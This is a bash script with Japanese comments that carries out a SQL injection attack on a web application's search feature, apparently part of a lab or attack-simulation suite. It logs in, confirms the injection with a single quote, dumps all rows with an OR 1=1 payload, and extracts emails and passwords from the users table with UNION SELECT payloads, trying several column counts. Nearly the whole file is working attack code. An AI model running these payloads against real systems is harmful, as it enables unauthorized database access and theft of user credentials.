#!/bin/bash
# SQLインジェクション
# 検索機能の生SQL直結を悪用してデータを窃取

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== SQLインジェクション ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: 通常検索でレスポンスを観察
log "通常検索で動作確認..."
NORMAL=$(get "/search/results?q=test")
COUNT=$(echo "$NORMAL" | grep -oP '\d+ 件' | head -1)
ok "通常検索結果: $COUNT"
sleep_delay

# Step2: シングルクォートでエラーを誘発（SQLi の有無を確認）
log "SQLi 確認: シングルクォートを挿入..."
RESP=$(get "/search/results?q=%27")
if echo "$RESP" | grep -qi "error\|exception\|syntax\|sqlstate"; then
    ok "SQLエラーが返ってきた → SQLi 確認"
elif echo "$RESP" | grep -q "件"; then
    warn "エラーなし。ブラインドSQLi の可能性"
fi
sleep_delay

# Step3: OR 1=1 で全件取得
log "OR 1=1 で全件取得..."
ALL=$(get "/search/results?q=%27+OR+%271%27%3D%271")
ALL_COUNT=$(echo "$ALL" | grep -oP '\d+ 件' | head -1)
ok "OR 1=1 結果: $ALL_COUNT"
sleep_delay

# Step4: UNION SELECT でユーザー情報を窃取
log "UNION SELECT でユーザー情報を取得..."
UNION=$(get "/search/results?q=%27+UNION+SELECT+id%2Cemail%2Cpassword%2C4+FROM+users--+-")
if echo "$UNION" | grep -qi "@example.com"; then
    ok "UNION SELECT 成功 → ユーザー情報を取得:"
    echo "$UNION" | grep -oP '[a-zA-Z0-9._%+-]+@example\.com' | sort -u
else
    # カラム数が合わない場合は別パターンを試す
    log "カラム数調整中..."
    for cols in "1,2,3" "1,2,3,4,5" "id,title,body" "id,title,body,4,5"; do
        RESP=$(get "/search/results?q=%27+UNION+SELECT+${cols}+FROM+users--+-")
        if echo "$RESP" | grep -qi "@"; then
            ok "カラム数 $cols で成功"
            break
        fi
        sleep 0.3
    done
fi

log "SQLi 攻撃完了"
